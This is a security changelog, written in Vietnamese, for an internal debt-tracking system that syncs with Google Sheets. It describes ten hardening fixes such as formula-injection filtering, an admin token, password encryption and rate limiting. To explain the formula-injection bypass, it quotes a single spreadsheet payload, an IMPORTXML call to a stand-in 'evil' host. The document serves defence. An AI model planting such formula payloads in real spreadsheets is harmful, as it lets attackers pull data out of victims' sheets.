# GHI CHÚ CHỈNH SỬA BẢO MẬT (SECURITY CHANGELOG)

Tài liệu này liệt kê các thay đổi bảo mật đã thực hiện trên mã nguồn hệ thống
**Kho Nợ → Google Sheet & Tự động Duyệt Nợ (PA23PT)**.

---

## Ngày 15/12/2026 — Đợt gia cố bảo mật

### Tóm tắt

| # | Hạng mục | Mức độ | Trạng thái |
|---|----------|--------|------------|
| 1 | Vá lỗ hổng bypass formula injection | Cao | ✅ Đã sửa |
| 2 | Chặn header injection qua cookie CR/LF | Trung bình | ✅ Đã sửa |
| 3 | Thêm xác thực quản trị `X-Admin-Token` | Cao | ✅ Đã thêm |
| 4 | Mã hóa mật khẩu trong `session.json` (AES-256-GCM) | Cao | ✅ Đã thêm |
| 5 | Giới hạn tốc độ đăng nhập (chống brute-force) | Trung bình | ✅ Đã thêm |
| 6 | Bỏ hardcode tên đăng nhập `npc\SaoVT` | Thấp | ✅ Đã sửa |
| 7 | Ép Chrome CDP chỉ bind loopback `127.0.0.1` | Cao | ✅ Đã thêm |
| 8 | Luôn kiểm tra chứng chỉ TLS (bỏ `KHONO_TLS_INSECURE`) | Trung bình | ✅ Đã sửa |
| 9 | Audit log ghi IP + hành động cho request đổi trạng thái | Trung bình | ✅ Đã thêm |
| 10 | Thêm SRI (`integrity`) cho CDN font-awesome/xlsx | Trung bình | ✅ Đã thêm |

---

## 1. Vá lỗ hổng formula injection (quan trọng)

**File:** `gsheet-browser-realtime.mjs`

Hàm `sanitizeFormulaText` và `formatPhoneForSheet` trước đây dùng regex
`/^[\t\r]*[=+\-@]/` — bỏ sót ký tự xuống dòng `\n` và khoảng trắng, cho phép
kẻ tấn công chèn `\n=IMPORTXML("http://evil",...)` để bypass cơ chế vô hiệu hóa.

**Đã sửa:** đổi regex thành `/^\s*[=+\-@]/` (bao phủ mọi loại khoảng trắng).

---

## 2. Chặn header injection qua cookie

**File:** `khono-guard.mjs`

Hàm `mergeSetCookies` trước đây không loại bỏ ký tự điều khiển CR/LF trong
tên/giá trị cookie. Đã thêm kiểm tra để **bỏ qua** cookie chứa `\r` hoặc `\n`.

---

## 3. Xác thực quản trị viên `X-Admin-Token` (MỚI)

**File:** `security.mjs`, `backend/routes.mjs`, `server.mjs`

Trước đây mọi request đổi trạng thái (POST/PUT/DELETE) — bao gồm cả API
**duyệt nợ CMIS** — chỉ được bảo vệ bởi CSRF, không có xác thực người dùng.
Bất kỳ máy nào trong LAN đều có thể gọi.

**Đã thêm:**
- Khi biến môi trường `ADMIN_TOKEN` được cấu hình, mọi request đổi trạng thái
  phải gửi đúng header `X-Admin-Token` (hoặc `Authorization: Bearer <token>`).
- `GET`/`HEAD`/`OPTIONS` vẫn mở để Dashboard tải được trạng thái.
- Nếu `ADMIN_TOKEN` chưa đặt → không chặn (tương thích ngược với hệ thống hiện tại).

**Cấu hình (systemd):**
```ini
# /etc/systemd/system/khono-dashboard.service
Environment=ADMIN_TOKEN=<chuỗi-bí-mật-ngẫu-nhiên>
```

**Frontend:**
- Dashboard (`frontend/`): thêm ô "Mã xác thực quản trị" trong modal Cấu hình API,
  lưu vào `localStorage` (`khono_admin_token`), tự gửi kèm mọi request.
- Giao diện cũ (`public/`): tự động chèn token từ `localStorage` vào mọi request;
  thêm ô nhập token trong modal đăng nhập.

---

## 4. Mã hóa mật khẩu trong `session.json` (MỚI)

**File:** `security.mjs`, `backend/state.mjs`, `server.mjs`

Trước đây mật khẩu AD Kho Nợ được lưu **dạng plaintext** trong `session.json`.

**Đã thêm:** mã hóa AES-256-GCM với khóa dẫn xuất (SHA-256) từ biến môi trường
`KHONO_SECRET_KEY`. Chuỗi mã hóa có tiền tố `enc:v1:`.

**Quy tắc tương thích:**
- Chưa đặt `KHONO_SECRET_KEY` → vẫn lưu plaintext như cũ (không phá vỡ phiên hiện tại).
- Chuỗi `session.json` cũ (plaintext) vẫn đọc được; lần lưu kế tiếp sẽ mã hóa lại.
- Quên/đổi `KHONO_SECRET_KEY` sau khi đã mã hóa → mật khẩu không giải mã được,
  hệ thống sẽ yêu cầu đăng nhập lại (an toàn, không rò rỉ).

**Cấu hình (systemd):**
```ini
Environment=KHONO_SECRET_KEY=<chuỗi-bí-mật-đủ-dài>
```

> ⚠️ Lưu ý: `KHONO_SECRET_KEY` phải giữ cố định giữa các lần khởi động; nếu đổi,
> các mật khẩu đã mã hóa sẽ không đọc lại được.

---

## 5. Giới hạn tốc độ đăng nhập (MỚI)

**File:** `security.mjs`, `backend/routes.mjs`, `server.mjs`

Endpoint đăng nhập (`/api/login`, `/api/dashboard/khono-login`) được bảo vệ chống
brute-force: tối đa **5 lần thất bại trong 5 phút**, sau đó chặn **15 phút**.

---

## 6. Bỏ hardcode tên đăng nhập

**File:** `server.mjs`, `public/index.html`

Xóa chuỗi mặc định `npc\SaoVT` khỏi mã nguồn và giao diện. Tài khoản AD giờ được
lấy từ biến môi trường `KHONO_USER` hoặc từ `session.json` đã lưu.

---

## 7. Ép Chrome CDP chỉ bind loopback

**File:** `gsheet-browser-realtime.mjs`

Thêm cờ `--remote-debugging-address=127.0.0.1` khi khởi chạy Chrome để cổng CDP
(9223..9228) chỉ mở trên loopback, ngăn máy khác trong LAN điều khiển phiên Google Sheet.

---

## 8. Luôn kiểm tra chứng chỉ TLS

**File:** `server.mjs`, `backend/khono-service.mjs`

Bỏ hẳn tùy chọn `KHONO_TLS_INSECURE=1`. Kết nối tới `khono.npc.com.vn` luôn
`rejectUnauthorized: true`, chống tấn công Man-in-the-Middle.

---

## 9. Audit log truy cập

**File:** `backend/routes.mjs`, `server.mjs`

Mọi request đổi trạng thái (POST/PUT/DELETE) đều ghi lại **IP nguồn + method + path**
vào nhật ký (tiền tố `[AUDIT]`). Request bị từ chối xác thực quản trị được ghi ở mức WARN.

---

## 10. SRI cho tài nguyên CDN

**File:** `public/index.html`

Thêm thuộc tính `integrity` (SHA-384) + `crossorigin="anonymous"` cho:
- Font Awesome 6.5.1 (cdnjs)
- XLSX 0.18.5 fallback (jsdelivr)

> Ghi chú: Google Fonts CSS không thể gắn SRI vì nội dung trả về thay đổi theo
> trình duyệt/User-Agent — đây là giới hạn chung của Google Fonts.

---

## Tệp cấu hình triển khai mới (Debian)

| File | Mục đích |
|------|----------|
| `scripts-debian/generate-secrets.sh` | Sinh `ADMIN_TOKEN` + `KHONO_SECRET_KEY` ngẫu nhiên, ghi file 0600 |
| `scripts-debian/nginx-https.conf.example` | Nginx HTTPS + chặn IP ngoài LAN cho :3355 |

---

## Danh sách file đã thay đổi

| File | Thay đổi |
|------|----------|
| `security.mjs` | **MỚI** — mã hóa, admin token, rate limiter |
| `test-security-hardening.mjs` | **MỚI** — kiểm chứng 6 tính năng trên |
| `test-security-attack-scenarios.mjs` | **MỚI** — 19 kịch bản tấn công pentest |
| `gsheet-browser-realtime.mjs` | Vá formula injection |
| `khono-guard.mjs` | Chặn cookie CR/LF |
| `backend/state.mjs` | Mã hóa mật khẩu session |
| `backend/routes.mjs` | Admin token + rate limit login |
| `server.mjs` | Bỏ hardcode, mã hóa mật khẩu, admin token, rate limit |
| `frontend/config.js` | Quản lý admin token |
| `frontend/js/api.js` | Gửi `X-Admin-Token` |
| `frontend/js/main.js` | Nhập/lưu admin token |
| `frontend/index.html` | Ô nhập admin token |
| `public/app.js` | Tự chèn admin token + lưu token khi đăng nhập |
| `public/index.html` | Bỏ hardcode, thêm ô nhập admin token |

---

## Cách kiểm chứng

```bash
node test-security-hardening.mjs          # 6 test tính năng bảo mật mới
node test-security-attack-scenarios.mjs   # 19 kịch bản tấn công pentest
node test-security.mjs                    # 6 test bảo mật gốc
node test-khono-guard.mjs                 # 7 test WAF/auth
node test-backend-api.mjs                 # 7 test API
node test-chart-stats.mjs                 # 7 test biểu đồ
```

> Lưu ý: trên Windows, chạy từng file bằng `node <file>` (không dùng `node --test`
> vì runner spawn subprocess có thể bị sandbox chặn).

---

## Khuyến nghị tiếp theo (chưa triển khai)

1. Triển khai HTTPS qua Nginx theo mẫu `scripts-debian/nginx-https.conf.example`
   (đã cung cấp file mẫu, cần áp dụng trên máy Debian thực tế).
2. Firewall (`ufw`/`iptables`) chặn cổng CDP 9223..9228 từ LAN (chỉ cho loopback).
3. Tách tài khoản Kho Nợ: 1 tài khoản đọc nợ (đối soát) + 1 tài khoản duyệt nợ (CMIS).
4. Cân nhắc mTLS nội bộ thay cho self-signed nếu hạ tầng cho phép.
